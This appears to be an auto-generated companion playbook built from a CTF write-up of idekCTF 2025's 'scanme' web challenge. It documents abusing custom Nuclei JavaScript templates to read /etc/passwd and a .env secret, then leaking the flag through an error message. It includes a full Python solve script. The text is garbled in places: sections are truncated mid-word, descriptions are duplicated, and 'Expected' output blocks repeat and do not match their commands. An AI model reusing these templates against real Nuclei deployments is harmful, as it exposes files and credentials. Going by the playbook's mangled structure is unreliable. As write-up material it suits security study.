# scanme

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2926304ABC53F5EA`
> Repository: siunam321/CTF-Writeups
> Original path: idekCTF-2025/web/scanme/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/idekCTF-2025/web/scanme/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** IdekCTF 2025
**Difficulty:** 

## Description

Contributor: @Zukane, @four0four, @kakarot Solved by: @siunam 3 solves / 487 points Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Concept

Contributor: @Zukane, @four0four, @kakarot Solved by: @siunam 3 solves / 487 points Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Objective

Reproduce the documented solution for scanme and recover the flag.

## Prerequisites

- Since we can run custom Nuclei template, maybe we could do that using some *feature* in the template? In Nuclei template, it has something called "Protocol", which according to the documentation, "they are designed to send targeted requests based on specific vulnerability". For instance, using the DNS protocol to send and receive DNS requests/responses. There are a total of 9 protocols. Let's go t

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source Code Review
- Leak the Flag
- Leak the Flag (command 2)
- Leak `SECRET` Environment Variable

## Tools

nmap, burpsuite, netcat, python, strings, file, docker

## Phases

### exploitation: Source Code Review

In this challenge, we can download a file: In attachments/Dockerfile, we can see that the flag file is copied to path /. The .env file is also copied to path /home/nuclei/: It also installed the latest version of Nuclei, which is version 3.4.7 at the time of this writeup: Finally, it ran command python app.py to start the web server: Let's understand the main logic of the application, attachments/app.py! In this application, it only has 2 routes, which are GET route / and POST route /scan. Since

```bash
┌[siunam♥Mercury]-(~/ctf/idekCTF-2025/web/scanme)-[2025.08.05|14:04:56(HKT)]
└> file scanme.tar.gz
scanme.tar.gz: gzip compressed data, was "scanme.tar", max compression, original size modulo 2^32 30720
┌[siunam♥Mercury]-(~/ctf/idekCTF-2025/web/scanme)-[2025.08.05|14:04:58(HKT)]
└> tar -v --extract --file scanme.tar.gz
attachments/
attachments/.env
attachments/Dockerfile
attachments/app.py
attachments/flag.txt
attachments/index.html
attachments/requirements.txt
```

**Expected:** [...]
WORKDIR /home/nuclei

COPY app.py .
COPY .env .
COPY index.html .
COPY requirements.txt .
COPY flag.txt /
[...]
...
[...]
RUN go install -v github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest
[...]
...
[...]
CMD ["python", "app.py"]
...
from flask import Flask, send_file, request, jsonify
[...]
app = Flask(__name__)
[...]
@app.route('/scan', methods=['POST'])
def scan():
    try:
        [...]
        port = request.form.get('port', '80')
        template_type = request.form.get('template_type', 'builtin')
        
        # Validate port
        try:
            port_num = int(port)
            if not (1 <= port_num <= 65535):
                raise ValueError()
        except ValueError:
            return jsonify({'success': False, 'error': 'Invalid port number'})
        [...]
    except subprocess.TimeoutExpired:
        [...]
    except Exception as e:
        [...]
...
@app.route('/scan', methods=['POST'])
def scan():
    try:
        [...]
        # Build target URL (localhost only)
        target = f"http://127.0.0.1:{port}"
        
        # Build Nuclei command
        cmd = ['nuclei', '-target', target, '-jsonl', '--no-color']
        [...]
    [...]
...
@app.

### flag_recovery: Leak the Flag

To test this, we can build the Docker container locally: Then, run the container, because we also need to run the server later on: Next, get an interactive shell inside the container: Now, let's try to use template /flag.txt and see what will happen: Wait, what? The template file's content is outputted into error message? Therefore, to leak the flag, we should *somehow* also leak the SECRET environment variable.

```bash
┌[siunam♥Mercury]-(~/ctf/idekCTF-2025/web/scanme/attachments)-[2025.08.05|16:03:28(HKT)]
└> docker run --rm -p 1337:1337 --name scanme scanme:latest
 * Serving Flask app 'app'
 * Debug mode: off
WARNING: This is a development server. Do not use it in a production deployment. Use a production WSGI server instead.
 * Running on all addresses (0.0.0.0)
 * Running on http://127.0.0.1:1337
 * Running on http://{target_ip}:1337
Press CTRL+C to quit
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/idekCTF-2025/web/scanme)-[2025.08.05|16:00:35(HKT)]
└> cd attachments 
┌[siunam♥Mercury]-(~/ctf/idekCTF-2025/web/scanme/attachments)-[2025.08.05|16:00:36(HKT)]
└> docker build . -t scanme:latest
[...]
...
nuclei@6c69356d0e5e:~$ nuclei -target http://127.0.0.1:80 -jsonl --no-color -t /flag.txt
[...]
[ERR] Could not find template '<REDACTED_FLAG>': could not find file: open /home/nuclei/nuclei-templates/<REDACTED_FLAG>: no such file or directory
[...]

### flag_recovery: Leak the Flag (command 2)

To test this, we can build the Docker container locally: Then, run the container, because we also need to run the server later on: Next, get an interactive shell inside the container: Now, let's try to use template /flag.txt and see what will happen: Wait, what? The template file's content is outputted into error message? Therefore, to leak the flag, we should *somehow* also leak the SECRET environment variable.

```bash
┌[siunam♥Mercury]-(~/ctf/idekCTF-2025/web/scanme)-[2025.08.05|16:04:05(HKT)]
└> docker exec -it scanme '/bin/bash'
nuclei@6c69356d0e5e:~$
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/idekCTF-2025/web/scanme)-[2025.08.05|16:00:35(HKT)]
└> cd attachments 
┌[siunam♥Mercury]-(~/ctf/idekCTF-2025/web/scanme/attachments)-[2025.08.05|16:00:36(HKT)]
└> docker build . -t scanme:latest
[...]
...
nuclei@6c69356d0e5e:~$ nuclei -target http://127.0.0.1:80 -jsonl --no-color -t /flag.txt
[...]
[ERR] Could not find template '<REDACTED_FLAG>': could not find file: open /home/nuclei/nuclei-templates/<REDACTED_FLAG>: no such file or directory
[...]

### analysis: Leak `SECRET` Environment Variable

Since we can run custom Nuclei template, maybe we could do that using some *feature* in the template? In Nuclei template, it has something called "Protocol", which according to the documentation, "they are designed to send targeted requests based on specific vulnerability". For instance, using the DNS protocol to send and receive DNS requests/responses. There are a total of 9 protocols. Let's go through them one by one. HTTP protocol: Sends HTTP requests Headless protocol: Using a headless brows

Documented artifact:
{
    "error": "[...]Excluded 1 headless template[s] (disabled as default), use -headless option to run headless templates.[...]",
    "success": false
}

### analysis: JavaScript Protocol: Arbitrary Code Execution?

According to the documentation, it has some built-in modules that can be imported. For instance, we can import the fs module to read files. With that said, let's try to read some files! If we run that custom template, it doesn't have any error/result. Now, how can we exfiltrate the content of the file? We're just reading it and not outputting to the stdout/stderr. Well, in JavaScript, we can use console.log to print out the value. Let's try that: Note: There are many more ways to achieve the sam

Documented artifact:
id: anything

info:
  name: anything
  author: anything
  severity: info

javascript:
  - code: |
      const fs = require('nuclei/fs');
      const content = fs.ReadFileAsString('/etc/passwd');

**Expected:** nuclei@f72b3012b71b:~$ cat  template.yaml 
> id: anything

info:
  name: anything
  author: anything
  severity: info

javascript:
  - code: |
      const fs = require('nuclei/fs');
      const content = fs.ReadFileAsString('/etc/passwd');
      console.log(content);
> EOF
nuclei@f72b3012b71b:~$ nuclei -target http://127.0.0.1:80 -jsonl --no-color -t template.yaml -v
[...]
[VER] [anything] Sent Javascript request to 127.0.0.1:80
[WRN] [anything] Could not execute request for http://127.0.0.1:80: [:RUNTIME] path /etc/passwd is outside nuclei-template directory and -lfa is not enabled
[...]
...
nuclei@f72b3012b71b:~$ nuclei -target http://127.0.0.1:80 -jsonl --no-color -t template.yaml -lfa
[...]
[INF] root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
[...]
...
┌[siunam♥Mercury]-(~/ctf/idekCTF-2025/web/scanme)-[2025.08.06|17:01:04(HKT)]
└> node
[...]
> require('/etc/passwd');
/etc/passwd:1
root:x:0:0:root:/root:/bin/bash
        ^

Uncaught SyntaxError: Unexpected token ':'
...
nuclei@f72b3012b71b:~$ find / -type f -name "*.js" 2>/dev/null
/home/nuclei/nuclei-templates/helpers/payloads/CVE-2018-25031.js
/usr/local/lib/python3.11/site-packages/wer

### analysis: JavaScript Protocol: Arbitrary Code Execution? (command 2)

According to the documentation, it has some built-in modules that can be imported. For instance, we can import the fs module to read files. With that said, let's try to read some files! If we run that custom template, it doesn't have any error/result. Now, how can we exfiltrate the content of the file? We're just reading it and not outputting to the stdout/stderr. Well, in JavaScript, we can use console.log to print out the value. Let's try that: Note: There are many more ways to achieve the sam

```javascript
const fs = require('nuclei/fs');
const content = fs.ReadFileAsString('/etc/passwd');
console.log(content);
```

**Expected:** nuclei@f72b3012b71b:~$ cat  template.yaml 
> id: anything

info:
  name: anything
  author: anything
  severity: info

javascript:
  - code: |
      const fs = require('nuclei/fs');
      const content = fs.ReadFileAsString('/etc/passwd');
      console.log(content);
> EOF
nuclei@f72b3012b71b:~$ nuclei -target http://127.0.0.1:80 -jsonl --no-color -t template.yaml -v
[...]
[VER] [anything] Sent Javascript request to 127.0.0.1:80
[WRN] [anything] Could not execute request for http://127.0.0.1:80: [:RUNTIME] path /etc/passwd is outside nuclei-template directory and -lfa is not enabled
[...]
...
nuclei@f72b3012b71b:~$ nuclei -target http://127.0.0.1:80 -jsonl --no-color -t template.yaml -lfa
[...]
[INF] root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
[...]
...
┌[siunam♥Mercury]-(~/ctf/idekCTF-2025/web/scanme)-[2025.08.06|17:01:04(HKT)]
└> node
[...]
> require('/etc/passwd');
/etc/passwd:1
root:x:0:0:root:/root:/bin/bash
        ^

Uncaught SyntaxError: Unexpected token ':'
...
nuclei@f72b3012b71b:~$ find / -type f -name "*.js" 2>/dev/null
/home/nuclei/nuclei-templates/helpers/payloads/CVE-2018-25031.js
/usr/local/lib/python3.11/site-packages/wer

### analysis: JavaScript Protocol: Arbitrary Code Execution? (command 3)

According to the documentation, it has some built-in modules that can be imported. For instance, we can import the fs module to read files. With that said, let's try to read some files! If we run that custom template, it doesn't have any error/result. Now, how can we exfiltrate the content of the file? We're just reading it and not outputting to the stdout/stderr. Well, in JavaScript, we can use console.log to print out the value. Let's try that: Note: There are many more ways to achieve the sam

```go
// Normalizepath normalizes path and returns absolute path
// it returns error if path is not allowed
// this respects the sandbox rules and only loads files from
// allowed directories
func NormalizePath(filePath string) (string, error) {
    if lfaAllowed {
        return filePath, nil
    }
    cleaned, err := fileutil.ResolveNClean(filePath, config.DefaultConfig.GetTemplateDir())
    if err != nil {
        return "", errorutil.NewWithErr(err).Msgf("could not resolve and clean path %v", filePath)
    }
    // only allow files inside nuclei-templates directory
    // even current working directory is not allowed
    if strings.HasPrefix(cleaned, config.DefaultConfig.GetTemplateDir()) {
        return cleaned, nil
    }
    return "", errorutil.New("path %v is outside nuclei-template directory and -lfa is not enabled", filePath)
}
```

**Expected:** nuclei@f72b3012b71b:~$ cat  template.yaml 
> id: anything

info:
  name: anything
  author: anything
  severity: info

javascript:
  - code: |
      const fs = require('nuclei/fs');
      const content = fs.ReadFileAsString('/etc/passwd');
      console.log(content);
> EOF
nuclei@f72b3012b71b:~$ nuclei -target http://127.0.0.1:80 -jsonl --no-color -t template.yaml -v
[...]
[VER] [anything] Sent Javascript request to 127.0.0.1:80
[WRN] [anything] Could not execute request for http://127.0.0.1:80: [:RUNTIME] path /etc/passwd is outside nuclei-template directory and -lfa is not enabled
[...]
...
nuclei@f72b3012b71b:~$ nuclei -target http://127.0.0.1:80 -jsonl --no-color -t template.yaml -lfa
[...]
[INF] root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
[...]
...
┌[siunam♥Mercury]-(~/ctf/idekCTF-2025/web/scanme)-[2025.08.06|17:01:04(HKT)]
└> node
[...]
> require('/etc/passwd');
/etc/passwd:1
root:x:0:0:root:/root:/bin/bash
        ^

Uncaught SyntaxError: Unexpected token ':'
...
nuclei@f72b3012b71b:~$ find / -type f -name "*.js" 2>/dev/null
/home/nuclei/nuclei-templates/helpers/payloads/CVE-2018-25031.js
/usr/local/lib/python3.11/site-packages/wer

### exploitation: Exploitation

Armed with above information, we can get the flag by: 1. Leak the SECRET environment variable via the JavaScript protocol 2. Leak the flag in the error message by using /flag.txt as the template file To automate the above steps, I've written the following Python solve script: solve.py Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
import re

class Solver:
    NUCLEI_TEMPLATE = '''
id: anything

info:
  name: anything
  author: siunam
  severity: info

%s
'''

    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.FLAG_FILE_PATH = '/flag.txt'
        self.SECRET_REGEX_PATTERN = re.compile(r'\[[^\]]+\]\s+(.*)')
        self.FLAG_REGEX_PATTERN = re.compile(r'(idek{.*?})')

    def leakSecret(self):
        javaScriptProtocol = '''
javascript:
  - code: |
      require('/home/nuclei/.env');
      log(SECRET);
'''.strip()
        data = {
            'port': 80,
            'template_type': 'custom',
            'builtin_template': 'anything',
            'template_content': Solver.NUCLEI_TEMPLATE % javaScriptProtocol
        }
        print(f'[*] Leaking the `SECRET` environment variable with the following template:\n{data["template_content"]}')

        responseJson = requests.post(f'{baseUrl}/scan', data=data).json()
        secretMatch = self.SECRET_REGEX_PATTERN.search(responseJson['output'])
        if secretMatch is None:
            print('[-] Failed to leak the `SECRET` environment variable')
            exit()

        secret = <REDACTED_SECRET>
        print(f'[+] Leaked `SECRET` environment variable: {secret}')
        return secret

    def leakFlag(self, secret):
        print('[*] Leaking the flag...')
        data = {
            'port': 80,
            'template_type': 'anything',
            'builtin_template': self.FLAG_FILE_PATH,
            'template_content': 'anything'
        }
        header = { 'X-Secret': secret }
        responseJson = requests.post(f'{baseUrl}/scan', data=data, headers=header).json()
        flagMatch = self.FLAG_REGEX_PATTERN.search(responseJson['error'])
        if flagMatch is None:
            print('[-] Failed to leak the flag')
            exit()
        
        flag = flagMatch.group(1)
        print(f'[+] Flag: {flag}')

    def solve(self):
        secret = <REDACTED_SECRET>
        self.leakFlag(secret)

if __name__ == '__main__':
    # baseUrl = 'http://localhost:1337' # for local testing
    baseUrl = 'https://scanme-c25da7b0bc463f53.instancer.idek.team'

    solver = Solver(baseUrl)
    solver.solve()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/idekCTF-2025/web/scanme)-[2025.08.06|19:28:19(HKT)]
└> python3 solve.py
[*] Leaking the `SECRET` environment variable with the following template:

id: anything

info:
  name: anything
  author: siunam
  severity: info

javascript:
  - code: |
      require('/home/nuclei/.env');
      log(SECRET);

[+] Leaked `SECRET` environment variable: 220dd99c96ed6d3724e13b3c808565c85e47a4489951241c
[*] Leaking the flag...
[+] Flag: <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `idekCTF-2025/web/scanme/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/idekCTF-2025/web/scanme/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
